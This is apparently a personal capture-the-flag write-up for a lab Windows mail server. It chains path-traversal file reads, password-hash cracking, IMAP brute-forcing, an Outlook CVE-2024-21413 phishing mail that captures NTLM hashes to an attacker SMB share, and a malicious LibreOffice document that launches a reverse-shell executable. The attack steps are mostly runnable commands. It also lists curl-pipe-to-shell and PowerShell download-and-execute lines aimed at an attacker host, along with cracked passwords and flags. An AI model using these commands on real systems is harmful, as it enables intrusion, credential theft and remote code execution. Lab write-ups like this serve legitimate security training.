# Enumeration

| Property              | Value                                                |
| --------------------- | ---------------------------------------------------- |
| IP                    | 10.10.11.14                                          |
| OS family             |                                                      |
| Ports                 | 25,80,110,135,139,143,445,465,587,993,5040,5985,7680 |
| Domain                |                                                      |
| Hostname              |                                                      |
| Web server            | Microsoft-IIS/10.0                                   |
| Web server language   | PHP/8.3.3                                            |
| Web server frameworks |                                                      |

## Foothold
Initial enumeration
- Interesting ports: SMTP (25, 465, 587), POP3 (110), HTTP (80), IMAP (143, 993), SMB, WUDO or Pando (7680)

Mail ports
- hMailServer
- Can auth with `AUTH LOGIN PLAIN`, then `DATA HELO EHLO MAIL NOOP QUIT RCPT RSET SAML TURN VRFY`
- Public exploit exists for "Microsoft Windows Mail"/Outlook: https://github.com/xaitax/CVE-2024-21413-Microsoft-Outlook-Remote-Code-Execution-Vulnerability (Google "microsoft windows mail exploit github")
	- Example from the README says the provided URL should be an SMB share

HTTP
- Download URL for instructions.pdf: http://mailing.htb/download.php?file=instructions.pdf
	- Contains creds `user`:`password`
	- Can use this URL for LFI, though RFI doesn't work
- `searchsploit hmailserver` says there might be an LFI vuln on the webadmin page
	- Suggests to look for creds in `../../../../../../../../../Program+Files/hmailserver/Bin/hmailserver.ini%00`
- Found users maya, ruy, gregory on the main page

Commands
```bash
nmap -T4 -sS -p- -sC -sV -oN nmap.txt $ip
enum4linux-ng -A $ip

curl 'http://mailing.htb/download.php?file=../../../../../../../../windows/system32/drivers/etc/hosts' -O testfile  # Confirms LFI
curl 'http://mailing.htb/download.php?file=../../../../../../../../../Program+Files+(x86)/hmailserver/Bin/hmailserver.ini' # Contains MD5 pass of admin

john --format=Raw-MD5 --wordlist=/usr/share/wordlists/rockyou.txt hashes_hmailserver_ini.txt  # homenetworkingadministrator

hydra -L users.txt -p homenetworkingadministrator -t 1 imap://mailing.htb  # finds administrator@mailing.htb:homenetworkingadministrator for mail services

# Capture hash with Microsoft Windows Mail CVE-2024-21413
sudo responder -I tun0
python3 CVE-2024-21413.py --server mailing.htb --username administrator@mailing.htb --password homenetworkingadministrator --sender gregory@mailing.htb --subject 'Service issue please click' --url '\\\\10.10.14.16\\smb\\revy' --port 587 --recipient 'maya@mailing.htb'  # Also sent one with '\\10.10.14.16\smb\revy'
# Obtained maya::MAILING:979ed9759a7e12f5:55AB67E7A4FF270DD4D271E5A9F4D512:010100000000000080CCAF514A11DC0126DE35051BAAE44C0000000002000800570036005600430001001E00570049004E002D005A005600500056003100470041004C0056004F00320004003400570049004E002D005A005600500056003100470041004C0056004F0032002E0057003600560043002E004C004F00430041004C000300140057003600560043002E004C004F00430041004C000500140057003600560043002E004C004F00430041004C000700080080CCAF514A11DC01060004000200000008003000300000000000000000000000002000001BE8C5AA6E9FAF65AC7D1F9476EC4773B725073381C5AABD925317C9E5B0767C0A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00310036000000000000000000
# Could try repeating for the other users if Maya's login is useless

john --format=netntlmv2 --wordlist=$ROCKYOU maya_ntlm_challenge_response_hash.txt # m4y4ngs4ri
nxc smb $ip -u maya -p m4y4ngs4ri  # Success
evil-winrm -i $ip -u maya -p m4y4ngs4ri  # Shell!
```
## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| Kernel version |       |
| OS name        |       |
| Mounts         |       |
| Hostname       |       |
Logged in as `maya`
- Has mail.py and a WindowsPowerShell directory in her home dir (Documents)
- Went through files on the system to find LibreOffice 7.4.0.1, which has exploit CVE-2023-2255: https://github.com/elweth-sec/CVE-2023-2255 to create a custom ODT file which loads external resources

Commands
```bash
whoami /priv  # SeUndockPrivilege,SeIncreaseWorkingSetPrivilege,SeTimeZonePrivilege,SeChangeNotifyPrivilege
net user  # Found user localadmin
net user localadmin  # Is in Administradores
net localgroup
netstat -ano | sls LISTEN  # Nothing new
Get-Process | % { try { [PSCustomObject]@{Name=$_.ProcessName;Path=$_.MainModule.FileName} } catch {} } | ft -AutoSize

nxc smb $ip -u maya -p m4y4ngs4ri --shares  # Read/Write to "Important Documents"
smbclient -U $user%$pass //$ip/'Important Documents'  # Nothing there
schtasks /query /fo LIST /v | sls "Task To Run" | findstr /v COM | findstr /v system32  # python.exe C:\Users\maya\Documents\mail.py -> task is MailPython\
schtasks /query /fo LIST /v /tn MailPython  # Only runs as user maya

# LibreOffice CVE-2023-2255 exploitation
dir 'C:\Program Files'  # Find LibreOffice and other software
type 'C:\Program Files\LibreOffice\program\version.ini'  # 7.4.0.1
python3 CVE-2023-2255.py --cmd 'C:\Users\maya\revy.exe' --output exploit.odt
smbclient -U $user%$pass //$ip/'Important Documents' # Works to get me a shell!
```
# Data
Users

| Username | Password                      | Hash | Email                     | Comments |
| -------- | ----------------------------- | ---- | ------------------------- | -------- |
|          | `homenetworkingadministrator` |      | administrator@mailing.htb |          |
| maya     | `m4y4ngs4ri`                  |      |                           |          |
|          |                               |      |                           |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash

```

# Flags

| user.txt | 134d4cd154e68faaca2c42c5c3783240 |
| -------- | -------------------------------- |
| root.txt | ea22bd5c336345610435646a5f6a7f66 |
# Lessons learned
LFI Windows exploitation
- Start by checking `../../../../windows/system32/drivers/etc/hosts`
- For interesting files under `Program Files`, check `Program Files (x86)` as well

SMTP
- Used for sending mails
- Use `telnet $ip 25` to interact with the server
- First command: `HELO dom.htb`
- Try to authenticate with `AUTH LOGIN` or `AUTH LOGIN PLAIN`, followed by communication in base64
- Remember to try authenticating with `username@dom.htb`
- TODO: build SMTP creds brute-force script because `hydra smtp://$ip` doesn't seem to work well -> `hydra imap://$ip` works though

Cracking passwords
- Data obtained with `responder` is challenge-response data for NTLM -> can be cracked with format `NetNTLMv2` (mode 5600 in `hashcat`)

Pwning easy boxes with CVEs
- When Googling a service, Google `$service $version exploit`, `$service $version github exploit`, and similar queries. Also use `searchsploit` for easy access to exploit PoCs.
- Search for versions of software in the webapp and versions of vulnerable services running on open ports
- For privilege escalation, refer to previously found software, and find software + their versions of software running on the host
	- Linux: internal open ports, running processes, `/opt`, and files in `/home/$user`
	- Windows: internal open ports, custom software in `Program Files`, 
- Find config files
	- Linux: `grep` and `find` for password strings

Quicker privilege escalation
- TODO: Create script for Linux (Bash) and Windows (PS/CMD) privilege escalation with simple commands that I know for remote invocation, e.g., remote calling with `curl http://atk.host/fislinpe.sh | sh` and `iex (iwr 'atk.host/fiswinpe.ps1')`
